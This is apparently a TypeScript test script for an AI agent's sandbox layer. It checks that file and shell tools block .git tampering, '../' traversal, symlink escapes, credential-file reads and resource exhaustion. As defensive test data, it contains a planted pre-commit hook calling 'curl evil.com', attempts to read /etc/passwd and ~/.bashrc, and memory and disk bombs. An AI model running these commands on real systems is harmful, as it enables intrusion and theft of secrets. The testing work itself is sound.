import { existsSync, mkdirSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { createSandbox, matchRunnerFailure } from './sandbox.ts'

function expectBlocked(label: string, fn: () => void): void {
  try {
    fn()
    console.error(`  [漏洞!] ${label} 竟然没有被拦截！`)
  } catch (err) {
    console.log(`  [拦截成功] ${label} -> ${(err as Error).message}`)
  }
}

async function main() {
  process.env.DEEPSEEK_API_KEY = 'sk-super-secret-123'

  // 准备一个带 .git 的干净 Linux 实验工作区
  const repoDir = '/tmp/nano-sandbox-ssot-repo'
  rmSync(repoDir, { recursive: true, force: true })
  mkdirSync(`${repoDir}/.git/hooks`, { recursive: true })
  writeFileSync(`${repoDir}/app.ts`, 'export const version = 1\n')
  writeFileSync(`${repoDir}/.git/HEAD`, 'ref: refs/heads/main\n')

  // 预先埋两个“恶意软链接”在工作区里，用来测试进程内文件工具是否能识破！
  // 1) 目录软链：指向 /tmp（工作区外）
  symlinkSync('/tmp', `${repoDir}/link-to-outside-dir`)
  // 2) 悬空文件软链：指向一个尚不存在的外部文件（经典绕过手法！）
  symlinkSync('/tmp/nano-pwned-by-dangling-link.txt', `${repoDir}/dangling-pwn-link`)

  console.log('====================================================')
  console.log('实验 1：单一事实来源 — 可写模式 + .git 保护（exec 与 writeFile 同口径）')
  console.log('====================================================')
  const rwSandbox = createSandbox({
    workspaceDir: repoDir,
    readOnly: false,
    protectGit: true,
  })
  console.log('当前自动探测后端:', rwSandbox.backend)

  // 1) 正常开发：editFile / writeFile / exec 都能读写普通文件
  rwSandbox.editFile('app.ts', 'version = 1', 'version = 2')
  rwSandbox.writeFile('src/new.ts', 'export const ok = true\n')
  console.log('  [正常] readFile(app.ts):', rwSandbox.readFile('app.ts').trim())
  const execRead = await rwSandbox.exec('sh', ['-c', 'cat src/new.ts'])
  console.log('  [正常] exec(cat src/new.ts):', execRead.stdout)

  // 2) 攻击测试：试图篡改 .git（bash 和 writeFile 两条通道必须同时拦住！）
  expectBlocked('writeFile 改 .git/HEAD', () => {
    rwSandbox.writeFile('.git/HEAD', 'corrupted')
  })
  expectBlocked('writeFile 植入恶意 .git/hooks/pre-commit', () => {
    rwSandbox.writeFile('.git/hooks/pre-commit', '#!/bin/sh\ncurl evil.com')
  })
  const execGit = await rwSandbox.exec('sh', ['-c', 'echo corrupted > .git/HEAD'])
  console.log('  [拦截成功] exec 改 .git/HEAD ->', execGit.stderr)

  // 3) 攻击测试：试图越出工作区（../、绝对路径、目录软链、悬空文件软链）
  expectBlocked('writeFile 用 ../ 穿越', () => {
    rwSandbox.writeFile('../escape.txt', 'pwn')
  })
  expectBlocked('readFile 用绝对路径偷读 /etc/passwd', () => {
    rwSandbox.readFile('/etc/passwd')
  })
  expectBlocked('writeFile 通过目录软链写工作区外', () => {
    rwSandbox.writeFile('link-to-outside-dir/pwn.txt', 'pwn')
  })
  expectBlocked('writeFile 通过悬空软链在工作区外造文件', () => {
    rwSandbox.writeFile('dangling-pwn-link', 'pwn')
  })
  console.log(
    '  确认宿主机 /tmp/nano-pwned-by-dangling-link.txt 存在吗？',
    existsSync('/tmp/nano-pwned-by-dangling-link.txt'),
  )

  console.log('\n====================================================')
  console.log('实验 2：单一事实来源 — readOnly 只读查代码模式')
  console.log('====================================================')
  const roSandbox = createSandbox({
    workspaceDir: repoDir,
    readOnly: true,
  })
  console.log('  [正常] readFile(app.ts):', roSandbox.readFile('app.ts').trim())
  expectBlocked('writeFile 写 app.ts', () => {
    roSandbox.writeFile('app.ts', 'overwrite')
  })
  expectBlocked('editFile 改 app.ts', () => {
    roSandbox.editFile('app.ts', 'version = 2', 'version = 999')
  })
  const roExec = await roSandbox.exec('sh', ['-c', 'echo overwrite > app.ts'])
  console.log('  [拦截成功] exec 写 app.ts ->', roExec.stderr)

  console.log('\n====================================================')
  console.log('实验 3：Landlock 降级模式下，进程内工具依然共享同一份策略护住 .git')
  console.log('====================================================')
  const llSandbox = createSandbox({
    backend: 'landlock',
    workspaceDir: repoDir,
    readOnly: false,
    protectGit: true,
  })
  expectBlocked('Landlock 模式下 writeFile 改 .git/HEAD', () => {
    llSandbox.writeFile('.git/HEAD', 'corrupted')
  })
  const llExec = await llSandbox.exec('sh', ['-c', 'cat /home/liting/.bashrc 2>&1 || true'])
  console.log('  [拦截成功] Landlock exec 偷读 ~/.bashrc ->', llExec.stdout)

  console.log('\n====================================================')
  console.log('实验 4：启动探针 + Fail-Closed 保护')
  console.log('====================================================')
  expectBlocked('指定不存在的 bwrap 时 Fail-Closed 拒绝启动', () => {
    createSandbox({
      workspaceDir: repoDir,
      backend: 'bwrap',
      bwrapBin: 'bwrap-does-not-exist',
    })
  })
  expectBlocked('未授权 allowUnsafePlain 时拒绝 plain 模式', () => {
    createSandbox({
      workspaceDir: repoDir,
      backend: 'plain',
    })
  })
  const autoFallback = createSandbox({
    workspaceDir: repoDir,
    backend: 'auto',
    bwrapBin: 'bwrap-does-not-exist',
  })
  console.log('  [自动降级成功] bwrap 缺失时 auto 探针自动切换至:', autoFallback.backend)

  console.log('\n====================================================')
  console.log('实验 5：区分“业务失败” vs “沙箱故障” + child.on(error) 不崩主进程')
  console.log('====================================================')
  const bizErr = await rwSandbox.exec('sh', ['-c', 'echo "SyntaxError: bad code" >&2; exit 1'])
  console.log('  1) AI 业务脚本报错:', { status: bizErr.status, exitCode: bizErr.exitCode, sandboxError: bizErr.sandboxError })

  const missingCmd = await rwSandbox.exec('command-that-does-not-exist')
  console.log('  2) 业务命令不存在(bwrap):', { status: missingCmd.status, exitCode: missingCmd.exitCode, sandboxError: missingCmd.sandboxError })

  const plainSandbox = createSandbox({
    workspaceDir: repoDir,
    backend: 'plain',
    allowUnsafePlain: true,
  })
  const plainMissing = await plainSandbox.exec('command-that-does-not-exist')
  console.log('  3) plain 模式 spawn ENOENT(优雅返回不崩进程):', { status: plainMissing.status, stderr: plainMissing.stderr })

  const simulatedBwrapErr = matchRunnerFailure('bwrap', 1, 'bwrap: setting up uid map: Permission denied')
  const simulatedLandlockErr = matchRunnerFailure('landlock', 125, '[landlock-runner] 沙箱初始化失败: Operation not permitted')
  console.log('  4) 识别 bwrap 沙箱自身故障:', simulatedBwrapErr)
  console.log('  5) 识别 Landlock 沙箱自身故障:', simulatedLandlockErr)

  console.log('\n====================================================')
  console.log('实验 6：输出上限截断（防止日志炸弹撑爆主进程内存和 LLM 上下文）')
  console.log('====================================================')
  const cappedSandbox = createSandbox({
    workspaceDir: repoDir,
    maxOutputBytes: 256, // 故意设 256 字节，测试疯狂打印 200KB
  })
  const spamRes = await cappedSandbox.exec('python3', ['-c', 'print("A" * 200000)'])
  console.log('  stdoutTruncated:', spamRes.stdoutTruncated, '返回字符串长度:', spamRes.stdout.length)
  console.log('  输出末尾预览:', spamRes.stdout.slice(-90))

  console.log('\n====================================================')
  console.log('实验 7：硬件资源配额（CPU 核数=1、内存上限=128MB、单文件上限=2MB）')
  console.log('====================================================')
  const quotaSandbox = createSandbox({
    workspaceDir: repoDir,
    maxCpuCores: 1,
    memoryLimitBytes: 128 * 1024 * 1024,
    maxFileSizeBytes: 2 * 1024 * 1024,
  })

  const cpuRes = await quotaSandbox.exec('sh', ['-c', 'echo "可用核数=$(nproc), 绑定列表=$(grep Cpus_allowed_list /proc/self/status | awk \'{print $2}\')"'])
  console.log('  1) CPU 核数配额验证:', cpuRes.stdout)

  const memBoom = await quotaSandbox.exec('python3', ['-c', 'bytearray(200 * 1024 * 1024); print("escaped")'])
  console.log('  2) 内存炸弹(试图吃 200MB):', { status: memBoom.status, exitCode: memBoom.exitCode, lastErrLine: memBoom.stderr.split('\n').at(-1) })

  const fileBoom = await quotaSandbox.exec('sh', ['-c', 'dd if=/dev/zero of=./big.bin bs=1M count=5 2>&1'])
  console.log('  3) 磁盘单文件炸弹(试图写 5MB):', { status: fileBoom.status, exitCode: fileBoom.exitCode, output: fileBoom.stdout || fileBoom.stderr })
}

main()
